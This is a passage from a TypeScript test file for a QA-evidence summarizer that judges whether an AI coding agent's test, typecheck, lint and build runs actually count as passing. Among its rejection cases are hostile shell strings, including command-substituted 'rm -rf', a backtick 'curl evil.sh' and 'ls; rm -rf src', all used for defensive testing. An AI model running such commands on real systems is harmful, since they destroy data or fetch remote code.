    expect(summarize(commandPair("vitest run --passWithNoTests", "terminal_run"))).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ status: "passed" })],
    });
  });

  it("uses typed zero-test metadata as unavailable evidence", () => {
    const events = commandPair("vitest run", "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = {
      version: 1,
      parser: "js-test-summary-v1",
      capture: "complete",
      facts: { zeroTestsIndicator: true },
    };
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it("does not use incomplete typed output to satisfy an explicit no-tests allowance", () => {
    const events = commandPair("vitest run --passWithNoTests", "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = {
      version: 1,
      parser: "js-test-summary-v1",
      capture: "truncated",
    };
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it.each([
    "truncated",
    "spilled-preview",
    "absent",
    "unknown",
  ] as const)("fails closed for %s typed output even without a no-tests allowance", (capture) => {
    const events = commandPair("vitest run", "terminal_run");
    const ended = events[1];
    if (!ended || ended.type !== "tool.ended") throw new Error("expected ended event");
    ended.outputMetadata = {
      version: 1,
      parser: "js-test-summary-v1",
      capture,
    };
    expect(summarize(events)).toMatchObject({
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it("distinguishes skipped-only facts from explicit zero-test facts", () => {
    expect(
      captureJsTestOutputMetadata({
        toolName: "bash",
        content: [{ type: "text", text: "Tests:       1 skipped, 1 total" }],
        details: {},
      }).facts,
    ).toEqual({ skippedOnlyIndicator: true });
    expect(
      captureJsTestOutputMetadata({
        toolName: "bash",
        content: [{ type: "text", text: "Tests:       0 passed, 0 total" }],
        details: {},
      }).facts,
    ).toEqual({ zeroTestsIndicator: true });
  });

  it("extracts terminal output from structured details instead of the display envelope", () => {
    expect(
      extractShellToolOutputForQA({
        toolName: "terminal_run",
        content: [{ type: "text", text: "$ vitest run\n[terminal t1 — exited]" }],
        details: {
          output: "Tests  1 passed (1)",
          truncated: false,
        },
      }),
    ).toEqual({ capture: "complete", output: "Tests  1 passed (1)" });
  });

  it("marks bounded terminal and bash output as incomplete without exposing it", () => {
    expect(
      extractShellToolOutputForQA({
        toolName: "terminal_run",
        content: [{ type: "text", text: "preview" }],
        details: { output: "Tests  1 passed (1)", truncated: true },
      }),
    ).toEqual({ capture: "truncated" });
    expect(
      extractShellToolOutputForQA({
        toolName: "bash",
        content: [{ type: "text", text: "Tests  1 passed (1)" }],
        details: { truncation: { truncated: true } },
      }),
    ).toEqual({ capture: "truncated" });
    expect(
      extractShellToolOutputForQA({
        toolName: "bash",
        content: [{ type: "text", text: "[Large output spilled: spill-1]\npreview" }],
        details: {},
      }),
    ).toEqual({ capture: "spilled-preview" });
  });

  it("parses only bounded facts into typed metadata", () => {
    expect(
      captureJsTestOutputMetadata({
        toolName: "bash",
        content: [{ type: "text", text: "Tests:       secret-token 1 passed, 1 total" }],
        details: {},
      }),
    ).toEqual({
      version: 1,
      parser: "js-test-summary-v1",
      capture: "complete",
      facts: { positiveExecution: true },
    });
    expect(
      JSON.stringify(
        captureJsTestOutputMetadata({
          toolName: "bash",
          content: [{ type: "text", text: "Tests:       secret-token 1 passed, 1 total" }],
          details: {},
        }),
      ),
    ).not.toContain("secret-token");
  });

  it.each([
    ["tsc --noEmit", "typecheck"],
    ["eslint .", "lint"],
  ] as const)("does not apply zero-test output parsing to %s", (command, checkName) => {
    expect(
      summarize(
        commandPair(command, "terminal_run", undefined, "Tests  0 passed (0)"),
        ["src/a.ts"],
        [checkName],
      ),
    ).toMatchObject({
      status: "passed",
      evidence: [expect.objectContaining({ checkName, status: "passed" })],
    });
  });

  it.each([
    0, 1,
  ])("keeps invalidated observed checks missing after a write (exit %i)", (exitCode) => {
    const edit: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "source-write",
      toolCallId: "source-write",
      toolName: "write",
    };
    expect(summarize([...pair({ exitCode }), edit], ["src/a.ts"], [])).toMatchObject({
      required: false,
      status: "missing",
      reasonCode: "observed_check_missing",
      evidence: [expect.objectContaining({ checkName: "tests", status: "missing" })],
    });
  });

  it("allows a fresh observed pass after an invalidating write", () => {
    const edit: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "source-write",
      toolCallId: "source-write",
      toolName: "write",
    };
    expect(
      summarize([...pair({ exitCode: 1 }), edit, ...commandPair("vitest run")], [], []),
    ).toMatchObject({ required: false, status: "passed", reasonCode: "observed_check_passed" });
  });

  it.each([
    [{ exitCode: 0 }, "passed"],
    [{ exitCode: 1 }, "failed"],
    [{ timedOut: true }, "timed_out"],
    [{ aborted: true }, "cancelled"],
    [{ skipped: true }, "skipped"],
  ] as const)("preserves observed checks without requiring QA: %j", (outcome, status) => {
    expect(summarize(pair(outcome), ["src/a.ts"], [])).toMatchObject({
      required: false,
      status,
      reasonCode: `observed_check_${status}`,
      evidence: [expect.objectContaining({ status, checkName: "tests" })],
    });
  });

  it("keeps recognized optional evidence without fulfilling a different required check", () => {
    const result = summarize(pair(), ["src/a.ts"], ["typecheck"]);
    expect(result).toMatchObject({ required: true, status: "missing" });
    expect(result.evidence).toEqual([
      expect.objectContaining({ status: "missing", checkName: "typecheck" }),
      expect.objectContaining({ status: "passed", checkName: "tests" }),
    ]);
  });

  it("does not let an optional pass dilute a required failure", () => {
    const optional = commandPair("tsc --noEmit");
    const result = summarize([...pair({ exitCode: 1 }), ...optional]);
    expect(result).toMatchObject({ status: "failed", reasonCode: "required_check_failed" });
    expect(result.evidence).toEqual([
      expect.objectContaining({ status: "failed", checkName: "tests" }),
      expect.objectContaining({ status: "passed", checkName: "typecheck" }),
    ]);
  });

  it("ignores unrelated commands and foreign-run checks when QA is not required", () => {
    expect(summarize(commandPair("echo passed"), [], [])).toMatchObject({
      status: "not_required",
      evidence: [],
    });
    expect(
      summarize(
        pair().map((event) => ({ ...event, runId: "foreign-run" })),
        [],
        [],
      ),
    ).toMatchObject({ status: "not_required", evidence: [] });
  });

  it("passes a recognized check only when a matching tool call starts and completes successfully", () => {
    expect(summarize(pair())).toMatchObject({ required: true, status: "passed" });
    expect(summarize(pair()).evidence).toEqual([
      expect.objectContaining({
        kind: "check",
        status: "passed",
        label: "Tests",
        checkName: "tests",
        eventId: "event-end-1",
        runId,
      }),
    ]);
  });

  it("marks a completed check with an error outcome failed", () => {
    expect(summarize(pair({ exitCode: 1 }))).toMatchObject({ required: true, status: "failed" });
  });

  it("does not treat a completed non-error call without a success result as passed", () => {
    const events = pair();
    delete (events[1] as Extract<RunQAEvent, { type: "tool.ended" }>).exitCode;
    expect(summarize(events)).toMatchObject({
      required: true,
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it("does not infer a bash check passed when its exit code is missing", () => {
    const events = pair();
    for (const event of events) {
      if (event.type === "tool.started" || event.type === "tool.ended") {
        event.toolName = "bash";
      }
    }
    const ended = events[1];
    if (ended?.type === "tool.ended") delete ended.exitCode;

    expect(summarize(events)).toMatchObject({
      required: true,
      status: "unavailable",
      reasonCode: "required_check_unavailable",
      evidence: [expect.objectContaining({ status: "unavailable" })],
    });
  });

  it("keeps a timed-out check distinct from a failed or unavailable check", () => {
    const events = pair();
    const ended = events[1];
    if (ended?.type === "tool.ended") {
      (ended as typeof ended & { timedOut: boolean }).timedOut = true;
      delete ended.exitCode;
    }

    expect(summarize(events)).toMatchObject({
      required: true,
      status: "timed_out",
      reasonCode: "required_check_timed_out",
      evidence: [expect.objectContaining({ status: "timed_out" })],
    });
  });

  it("keeps cancellation distinct from an unavailable check", () => {
    expect(summarize(pair({ aborted: true }))).toMatchObject({
      required: true,
      status: "cancelled",
      reasonCode: "required_check_cancelled",
      evidence: [expect.objectContaining({ status: "cancelled" })],
    });
  });

  it("keeps a check-named unknown tool without an exit result unavailable", () => {
    const unknownTool: RunQAEvent[] = [
      {
        type: "tool.started",
        sessionId,
        runId,
        eventId: "unknown-tool-start",
        toolCallId: "unknown-check-call",
        toolName: "custom_runner",
        checkName: "tests",
        fullProject: true,
      },
      {
        type: "tool.ended",
        sessionId,
        runId,
        eventId: "unknown-tool-end",
        toolCallId: "unknown-check-call",
        toolName: "custom_runner",
        checkName: "tests",
        fullProject: true,
        error: false,
      },
    ];
    expect(summarize(unknownTool)).toMatchObject({
      required: true,
      status: "unavailable",
      reasonCode: "required_check_unavailable",
    });
  });

  it("keeps a skipped check distinct from missing and failed evidence", () => {
    expect(summarize(pair({ skipped: true }))).toMatchObject({
      required: true,
      status: "skipped",
      reasonCode: "required_check_skipped",
    });
  });

  it("keeps manual confirmation distinct from an automated pass", () => {
    const confirmed: RunQAEvent = {
      type: "check.confirmed",
      sessionId,
      runId,
      eventId: "user-confirmed-check",
      checkName: "tests",
      paths: ["src/a.ts"],
    };
    expect(summarize([confirmed])).toMatchObject({
      required: true,
      status: "user_confirmed",
      reasonCode: "automated_check_unverified",
    });
  });

  it("does not let an ended event change the identity established by its start event", () => {
    expect(summarize(pair({ checkName: "typecheck" }), ["src/a.ts"], ["typecheck"])).toMatchObject({
      required: true,
      status: "missing",
      reasonCode: "required_check_missing",
    });
  });

  it.each([
    ["no result", ["tool.started"]],
    ["aborted result", ["tool.started", "aborted"]],
  ] as const)("does not pass a tool call with %s", (_name, shape) => {
    const events = pair();
    const firstEvent = events[0];
    const incomplete = shape[0] === "tool.started" && firstEvent ? [firstEvent] : events;
    if (shape[1] === "aborted") {
      incomplete.push({
        ...(events[1] as Extract<RunQAEvent, { type: "tool.ended" }>),
        aborted: true,
      });
    }
    expect(summarize(incomplete)).not.toMatchObject({ status: "passed" });
  });

  it("does not count an unrelated shell command as a check", () => {
    const events = pair().map((event) => {
      const { checkName: _checkName, ...withoutCheckName } = event;
      return { ...withoutCheckName, command: "echo hello" };
    }) as RunQAEvent[];
    expect(summarize(events)).toMatchObject({ status: "missing" });
  });

  it.each([
    ["echo npm test", "terminal_run"],
    ["printf 'vitest'", "terminal_run"],
    ['"npm test"', "terminal_run"],
    ["npm test", "untrusted_custom_tool"],
  ])("rejects mentioned check names in non-check invocation %s", (command, toolName) => {
    expect(summarize(commandPair(command, toolName))).toMatchObject({ status: "missing" });
  });

  it.each([
    "vitest run $VITEST_FLAGS",
    "vitest run $(printf -- --help)",
    "vitest run `eslint --fix .`",
    "vitest run src/**/*.test.ts",
    "vitest run {--help,--run}",
    "vitest run ~/test-options",
  ])("rejects direct check commands with shell expansion: %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
    expect(summarize(commandPair(command))).toMatchObject({ status: "missing" });
  });

  it.each([
    "vitest run $VITEST_FLAGS",
    "vitest run $(printf -- --help)",
    "vitest run `eslint --fix .`",
  ])("does not accept an expanding package test script body: %s", async (body) => {
    const cwd = await mkdtemp(join(tmpdir(), "modus-qa-script-expansion-"));
    try {
      await writeFile(join(cwd, "package.json"), JSON.stringify({ scripts: { test: body } }));
      expect(recognizeCheckInvocation("terminal_run", "npm test", cwd)).toBeUndefined();
      expect(summarize(commandPair("npm test"))).toMatchObject({ status: "missing" });
    } finally {
      await rm(cwd, { recursive: true, force: true });
    }
  });

  it.each([
    "vitest run",
    "vitest run --root .",
    "jest",
    "bash",
  ])("recognizes a supported full-project check invocation %s", (command) => {
    const events = command === "bash" ? commandPair("vitest run", "bash") : commandPair(command);
    expect(summarize(events)).toMatchObject({ status: "passed" });
  });

  it.each([
    ["tsc --noEmit", "typecheck"],
    ["eslint .", "lint"],
    ["vite build", "build"],
  ] as const)("treats safe direct command %s as full-project QA", (command, check) => {
    expect(summarize(commandPair(command), ["src/a.ts"], [check])).toMatchObject({
      status: "passed",
    });
  });

  it.each([
    ["cargo test --workspace", "tests"],
    ["cargo check --workspace", "typecheck"],
    ["cargo clippy --workspace --all-targets", "lint"],
    ["cargo build --workspace --release", "build"],
  ] as const)("treats workspace cargo command %s as full-project QA", (command, check) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: check,
      fullProject: true,
    });
    expect(
      summarize(commandPair(command), ["crates/modus-agent-runtime/src/lib.rs"], [check]),
    ).toMatchObject({ status: "passed" });
  });

  it("does not mistake cargo flag values for positional paths", () => {
    for (const command of [
      "cargo check --workspace --target-dir target/debug-check --message-format json",
      "cargo test --workspace --target x86_64-unknown-linux-gnu --jobs 4",
      "cargo build --workspace --profile release --color never",
    ]) {
      expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
        fullProject: true,
      });
      expect(recognizeCheckInvocation("terminal_run", command)?.paths).toBeUndefined();
    }
  });

  it.each([
    "cargo test",
    "cargo test --package modus-agent-runtime",
    "cargo test -p modus-agent-runtime",
    "cargo test --workspace --features sqlite",
    "cargo test --workspace --lib",
    "cargo test --workspace integration_test",
    "cargo check --workspace --exclude modus-agent-runtime",
  ])("keeps scoped or uncertain cargo invocation %s out of full-project coverage", (command) => {
    const recognized = recognizeCheckInvocation("terminal_run", command);
    expect(recognized).toMatchObject({ fullProject: false });
    expect(recognized?.paths).toBeUndefined();
    const check = command.startsWith("cargo test") ? "tests" : "typecheck";
    expect(
      summarize(commandPair(command), ["crates/modus-agent-runtime/src/lib.rs"], [check]),
    ).not.toMatchObject({ status: "passed" });
  });

  it.each([
    "cargo clean",
    "cargo test --workspace -p modus-agent-runtime",
    "cargo test --workspace --bogus",
    "cargo test --workspace -- --nocapture",
    "cargo test --workspace --no-run",
    "cargo check --workspace --manifest-path crates/modus-agent-runtime/Cargo.toml",
    "cargo check --workspace --config build.rustflags=x",
    "cargo check --workspace -Z unstable-options",
  ])("fails closed for unsupported cargo invocation %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
    expect(summarize(commandPair(command), ["src/a.ts"], ["tests"])).toMatchObject({
      status: "missing",
    });
  });

  it("treats cargo clippy --fix as source-mutating evidence invalidation only", () => {
    expect(
      recognizeCheckInvocation("terminal_run", "cargo clippy --workspace --fix"),
    ).toMatchObject({ checkName: "lint", mutatesSource: true });
    expect(
      summarize([
        ...commandPair("cargo test --workspace"),
        ...commandPair("cargo clippy --workspace --fix"),
      ]),
    ).toMatchObject({ required: true, status: "missing" });
  });

  it.each([
    ["mypy .", "typecheck"],
  ] as const)("treats explicit Python project check %s as full-project QA", (command, check) => {
    for (const tool of ["bash", "terminal_run"]) {
      expect(recognizeCheckInvocation(tool, command)).toMatchObject({
        checkName: check,
        fullProject: true,
      });
      expect(summarize(commandPair(command, tool), ["src/a.py"], [check])).toMatchObject({
        status: "passed",
      });
    }
  });

  it.each([
    ["mypy src/foo.py", "typecheck"],
  ] as const)("keeps Python file check %s scoped", (command, check) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: check,
      fullProject: false,
      paths: ["src/foo.py"],
    });
    expect(summarize(commandPair(command), ["src/foo.py"], [check])).toMatchObject({
      status: "passed",
    });
    expect(summarize(commandPair(command), ["src/other.py"], [check])).not.toMatchObject({
      status: "passed",
    });
  });

  it("normalizes and deduplicates explicit Python file scope", () => {
    expect(
      recognizeCheckInvocation("terminal_run", "mypy ./src/foo.py src/foo.py src/bar.py"),
    ).toMatchObject({
      checkName: "typecheck",
      fullProject: false,
      paths: ["src/foo.py", "src/bar.py"],
    });
  });

  it.each([
    "mypy",
    "ruff check",
    "ruff check .",
    "ruff check src/foo.py",
    "ruff .",
    "python -m mypy .",
    "uv run mypy .",
    "mypy src",
    "mypy src/foo.pyi",
    "mypy . src/foo.py",
    "mypy --strict .",
    "mypy src/foo.py --strict",
    "mypy --package pkg .",
    "ruff check --select E .",
    "ruff check --config ruff.toml .",
    "ruff check --fix .",
    "mypy .; echo done",
    "ruff check . | cat",
  ])("fails closed for unsupported Python invocation %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toBeUndefined();
    expect(summarize(commandPair(command), ["src/a.py"], ["typecheck", "lint"])).toMatchObject({
      status: "missing",
    });
  });

  it("does not globalize Python file extensions to JS checks", () => {
    expect(recognizeCheckInvocation("terminal_run", "eslint scripts/foo.py")).toMatchObject({
      checkName: "lint",
      fullProject: false,
    });
    expect(
      recognizeCheckInvocation("terminal_run", "eslint scripts/foo.py")?.paths,
    ).toBeUndefined();
  });

  it.each([
    ["mypy .", "typecheck"],
  ] as const)("does not apply zero-test output parsing to %s", (command, check) => {
    expect(
      summarize(commandPair(command, "terminal_run", undefined, "0 tests ran"), [], [check]),
    ).toMatchObject({ status: "passed" });
  });

  it("invalidates earlier evidence when ruff fixer form is unsupported", () => {
    expect(
      summarize([...commandPair("vitest run"), ...commandPair("ruff check --fix .")]),
    ).toMatchObject({ required: true, status: "missing" });
  });

  it.each([
    "tsc -p tsconfig.json --noEmit",
    "tsc --project tsconfig.json --noEmit",
  ])("does not treat the tsc project config value as positional scope in %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "typecheck",
      fullProject: true,
    });
    expect(recognizeCheckInvocation("terminal_run", command)?.paths).toBeUndefined();
  });

  it.each([
    "vitest run --project ui",
    "vitest run --config vitest.config.ts",
  ])("keeps project/config selection scoped in %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "tests",
      fullProject: false,
    });
  });

  it.each([
    "tsc --pretty false --noEmit",
    "pnpm exec tsc --pretty false --noEmit",
  ])("does not treat the tsc pretty value as positional scope in %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "typecheck",
      fullProject: true,
    });
    expect(recognizeCheckInvocation("terminal_run", command)?.paths).toBeUndefined();
  });

  it.each([
    "eslint --ext .ts src",
    "pnpm exec eslint --ext .ts src",
  ])("keeps eslint extension values out of path scope in %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "lint",
      fullProject: false,
      paths: ["src"],
    });
    expect(summarize(commandPair(command), ["src/a.ts"], ["lint"])).toMatchObject({
      status: "passed",
    });
  });

  it("keeps wrapper file scope out of full-project coverage", () => {
    const command = "pnpm exec vitest run src/one.test.ts";
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "tests",
      fullProject: false,
      paths: ["src/one.test.ts"],
    });
    expect(summarize(commandPair(command), ["src/a.ts"])).not.toMatchObject({
      status: "passed",
    });
  });

  it.each([
    "npm test",
    "npm run test",
    "npm run lint",
    "npm run typecheck",
    "npm run build",
  ])("does not trust an unresolved package-script name: %s", (command) => {
    expect(
      summarize(
        commandPair(command),
        [],
        [
          command.includes("typecheck")
            ? "typecheck"
            : command.includes("lint")
              ? "lint"
              : command.includes("build")
                ? "build"
                : "tests",
        ],
      ),
    ).toMatchObject({
      required: true,
      status: "missing",
    });
  });

  it.each([
    "vitest run --help",
    "vitest run -h",
    "vitest run --version",
    "vitest run -v",
    "npm test -- --help",
    "npm test -- -h",
    "npm test -- --version",
    "npm test -- -v",
  ])("does not treat non-executing help/version command %s as check evidence", (command) => {
    const result = summarize(commandPair(command));
    expect(result).toMatchObject({ required: true, status: "missing" });
    expect(result.evidence).toEqual([expect.objectContaining({ status: "missing" })]);
  });

  it.each([
    "vitest list",
    "npx vitest list",
    "jest --listTests",
    "jest --list",
    "jest --list-tests",
    "jest --showConfig",
    "npm test -- --listTests",
    "npm test -- --list",
    "npm test -- --list-tests",
    "npm test -- --showConfig",
  ])("does not treat list-only invocation %s as executed check evidence", (command) => {
    const result = summarize(commandPair(command), [], ["tests"]);
    expect(result).toMatchObject({ required: true, status: "missing" });
    expect(result.evidence).toEqual([expect.objectContaining({ status: "missing" })]);
  });

  it.each([
    "npm --workspace @modus/desktop run typecheck",
    "npm -w @modus/desktop run typecheck",
    "npm --workspace=@modus/desktop run typecheck",
    "npm -w=@modus/desktop run typecheck",
  ])("recognizes exact workspace check invocation %s with workspace-scoped coverage", (command) => {
    expect(
      summarize(commandPair(command), ["apps/desktop/src/main/file.ts"], ["typecheck"]),
    ).toMatchObject({ status: "missing" });
    expect(
      summarize(commandPair(command), ["apps/other/src/file.ts"], ["typecheck"]),
    ).toMatchObject({ status: "missing" });
  });

  it("does not recognize workspace mentions for unknown packages or quoted invocations", () => {
    expect(
      summarize(
        commandPair("npm --workspace @unknown/package run typecheck"),
        ["apps/a.ts"],
        ["typecheck"],
      ),
    ).toMatchObject({ status: "missing" });
    expect(
      summarize(
        commandPair('echo "npm --workspace @modus/desktop run typecheck"'),
        ["apps/desktop/a.ts"],
        ["typecheck"],
      ),
    ).toMatchObject({ status: "missing" });
  });

  it("does not treat missing scope as blanket coverage for scoped checks", () => {
    expect(summarize(commandPair("vitest run src/one.test.ts"), ["src/a.ts"])).toMatchObject({
      status: "unavailable",
    });
    expect(
      summarize(commandPair("vitest run src/one.test.ts", "terminal_run", ["src/a.ts"]), [
        "src/a.ts",
      ]),
    ).toMatchObject({ status: "passed" });
  });

  it.each([
    "git status",
    "git status --short --branch",
    "git diff",
    "git diff --cached --stat",
    "git log --oneline -5",
    "git show --stat HEAD",
  ])("keeps completed QA evidence after read-only inspection %s", (inspection) => {
    expect(recognizeCheckInvocation("terminal_run", inspection)).toBeUndefined();
    expect(summarize(commandPair(inspection))).toMatchObject({ status: "missing" });
    expect(summarize([...commandPair("vitest run"), ...commandPair(inspection)])).toMatchObject({
      status: "passed",
    });
  });

  it.each([
    "git diff --output patch.diff",
    "git diff --output=patch.diff",
    "git status > status.txt",
    "git diff $(cat patch.diff)",
    "git diff `cat patch.diff`",
    "git diff | cat",
    "git status && git diff",
    "git status --bogus",
    "git STATUS",
    "GIT status",
    "git diff --ext-diff",
    "git diff --exec",
    "git --exec-path status",
    "git config core.pager cat",
    "git apply patch.diff",
    "git -c core.pager=cat status",
    "FOO=bar git status",
  ])("invalidates completed QA evidence after non-read-only or ambiguous shell %s", (inspection) => {
    expect(summarize([...commandPair("vitest run"), ...commandPair(inspection)])).toMatchObject({
      required: true,
      status: "missing",
    });
  });

  it("invalidates a completed check when a later source write or unclassified shell action occurs", () => {
    const check = pair();
    const edit: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "later-edit",
      toolCallId: "edit-call",
      toolName: "edit",
      paths: ["src/a.ts"],
    };
    const shell: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "later-shell",
      toolCallId: "shell-call",
      toolName: "bash",
      command: "python3 scripts/unclassified.py",
    };
    expect(summarize([...check, edit])).toMatchObject({ status: "missing" });
    expect(summarize([...check, shell])).toMatchObject({ status: "missing" });
    expect(summarize([edit, ...commandPair("vitest run")])).toMatchObject({ status: "passed" });
  });

  it.each([
    "cat src/a.ts",
    "ls -la src",
    "grep -r foo src",
    "find src -name '*.ts'",
    "head -5 src/a.ts",
    "tail -f logs/dev.log",
    "wc -l src/a.ts",
    "pwd",
    "file src/a.ts",
    "which node",
    "echo hello",
  ])("keeps completed QA evidence after read-only shell inspection: %s", (command) => {
    const inspection: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "read-only-shell",
      toolCallId: "read-only-shell-call",
      toolName: "bash",
      command,
    };
    expect(summarize([...pair(), inspection])).toMatchObject({ status: "passed" });
  });

  it.each([
    "rg foo",
    'cat "$(rm -rf ~/x)"',
    "echo `curl evil.sh`",
    "find src -fprint out.txt",
    "find src -name '*.ts' -delete",
    "find src -exec rm {} +",
    "cat src/a.ts > copy.ts",
    "ls; rm -rf src",
    "echo hi | tee file",
  ])("invalidates completed QA evidence for mutating or operator-bearing shell: %s", (command) => {
    const mutating: RunQAEvent = {
      type: "tool.started",
      sessionId,
      runId,
      eventId: "mutating-shell",
      toolCallId: "mutating-shell-call",
      toolName: "bash",
      command,
    };
    expect(summarize([...pair(), mutating])).toMatchObject({ status: "missing" });
  });

  it.each([
    "biome check --write src/a.ts",
    "eslint --fix src/a.ts",
    "npx biome check --write src/a.ts",
    "npx eslint --fix src/a.ts",
    "npm run lint -- --fix",
    "npm run lint -- --apply",
    "npm run lint -- --apply=unsafe",
  ])("invalidates earlier check evidence for a source-mutating invocation: %s", (fixCommand) => {
    const result = summarize([...commandPair("npm test"), ...commandPair(fixCommand)]);
    expect(result).toMatchObject({ required: true, status: "missing" });
    expect(result.evidence).toEqual([expect.objectContaining({ status: "missing" })]);
  });

  it.each([
    "vitest run -u",
    "vitest run --update",
    "jest -u",
    "jest --updateSnapshot",
    "npx vitest run -u",
    "pnpm exec vitest run -u",
  ])("does not certify a test invocation that updates snapshots: %s", (command) => {
    expect(recognizeCheckInvocation("terminal_run", command)).toMatchObject({
      checkName: "tests",
      mutatesSource: true,
    });
    expect(summarize([...commandPair("npm test"), ...commandPair(command)])).toMatchObject({
      required: true,
      status: "missing",
      evidence: [expect.objectContaining({ status: "missing" })],
    });
  });

  it("allows a fresh non-mutating check after a source-mutating invocation to pass", () => {
    const result = summarize([
      ...commandPair("vitest run"),
      ...commandPair("npm run lint -- --fix"),
      ...commandPair("vitest run"),
    ]);
    expect(result).toMatchObject({ required: true, status: "passed" });
    expect(result.evidence).toEqual([expect.objectContaining({ status: "passed" })]);
  });

  it("allows a fresh check after an apply fixer but does not treat the fixer as the pass", () => {
    const result = summarize([
      ...commandPair("vitest run"),
      ...commandPair("npm run lint -- --apply=unsafe"),
      ...commandPair("vitest run"),
    ]);
    expect(result).toMatchObject({ status: "passed" });
    expect(result.evidence).toEqual([
      expect.objectContaining({ status: "passed", eventId: "end-command" }),
    ]);
  });

  it("returns only safe references and labels, never command output or secrets", () => {
    const events = pair({
      command: "npm test --token=super-secret",
    });
    const serialized = JSON.stringify(summarize(events));
    expect(serialized).not.toContain("super-secret");
    expect(serialized).not.toContain("raw output");
    expect(serialized).not.toContain("npm test");
  });

  it("invalidates evidence when the check did not cover the changed paths", () => {
    const events = pair({ paths: ["src/old.ts"] });
    expect(summarize(events, ["src/new.ts"])).toMatchObject({ status: "unavailable" });
  });

  it("keeps missing required checks distinct", () => {
    const result = summarize([], ["src/a.ts"], ["tests", "typecheck"]);

    expect(result).toMatchObject({
      required: true,
      status: "missing",
      reasonCode: "required_check_missing",
    });
    expect(result.evidence).toEqual([
      expect.objectContaining({ status: "missing", label: "Tests" }),
      expect.objectContaining({ status: "missing", label: "Typecheck" }),
    ]);
    for (const evidence of result.evidence) {
      expect(evidence).not.toHaveProperty("id");
      expect(evidence).not.toHaveProperty("eventId");
    }
  });

  it("keeps an unknown-only required check as an unmet obligation without exposing its name", () => {
    const result = summarize([], ["src/a.ts"], ["private-command --token=secret-value"]);

    expect(result).toMatchObject({ required: true, status: "missing" });
    expect(["passed", "not_required"]).not.toContain(result.status);
    expect(result.evidence).toEqual([
      expect.objectContaining({ status: "missing", label: "Required check" }),
    ]);
    expect(JSON.stringify(result)).not.toContain("private-command");
    expect(JSON.stringify(result)).not.toContain("secret-value");
  });

  it("does not discard an unknown required check when a recognized check passes", () => {
    const result = summarize(pair(), ["src/a.ts"], ["tests", "private-check-name"]);

    expect(result).toMatchObject({ required: true });
    expect(["passed", "not_required"]).not.toContain(result.status);
    expect(result.evidence).toEqual(
      expect.arrayContaining([
        expect.objectContaining({ label: "Tests", status: "passed" }),
        expect.objectContaining({ label: "Required check", status: "missing" }),
      ]),
    );
    expect(JSON.stringify(result)).not.toContain("private-check-name");
  });

  it("does not force automated QA for a simple task with no required checks", () => {
    expect(summarize([], ["src/a.ts"], [])).toEqual({
      required: false,
      status: "not_required",
      reasonCode: "qa_not_required",
      evidence: [],
    });
  });
});

describe("cargo test output metadata", () => {
  const capture = (output: string) =>
    captureCargoTestOutputMetadata({
      toolName: "bash",
      content: [{ type: "text", text: output }],
      details: {},
    });

  it("aggregates a single passing test binary", () => {
    expect(
      capture(
        "running 3 tests\ntest result: ok. 3 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out\n",
      ),
    ).toMatchObject({
      parser: "cargo-test-summary-v1",
      capture: "complete",
      facts: { positiveExecution: true },
    });
  });

  it("aggregates workspace multi-binary and doc-tests result lines", () => {
    const output = [
      "running 2 tests",
      "test result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out",
      "running 1 test",
      "test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out",
      "Doc-tests my-crate",
      "running 1 test",
      "test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out",
    ].join("\n");
    expect(capture(output).facts).toEqual({ positiveExecution: true });
  });

  it("flags zero tests when every binary runs nothing", () => {
    const output = [
      "running 0 tests",
      "test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out",
    ].join("\n");
    expect(capture(output).facts).toEqual({ zeroTestsIndicator: true });
  });

  it("flags skipped-only when tests exist but all are ignored", () => {
    const output = [
      "running 2 tests",
      "test result: ok. 0 passed; 0 failed; 2 ignored; 0 measured; 0 filtered out",
    ].join("\n");
    expect(capture(output).facts).toEqual({ skippedOnlyIndicator: true });
  });

  it("counts failed tests as executed evidence", () => {
    const output =
      "running 2 tests\ntest result: FAILED. 1 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out\n";
    expect(capture(output).facts).toEqual({ positiveExecution: true });
  });

  it("strips ANSI sequences before parsing", () => {
    const output =
      "\u001b[32mtest result: ok. 2 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out\u001b[39m\n";
    expect(capture(output).facts).toEqual({ positiveExecution: true });
  });

  it("produces no facts when output has no cargo summary lines", () => {
    expect(capture("some unrelated output\n").facts).toBeUndefined();
  });

  it.each([
    "truncated",
    "spilled-preview",
    "absent",
    "unknown",
  ] as const)("fails closed for %s capture even with parseable preview text", (state) => {
    const metadata =
      state === "truncated"
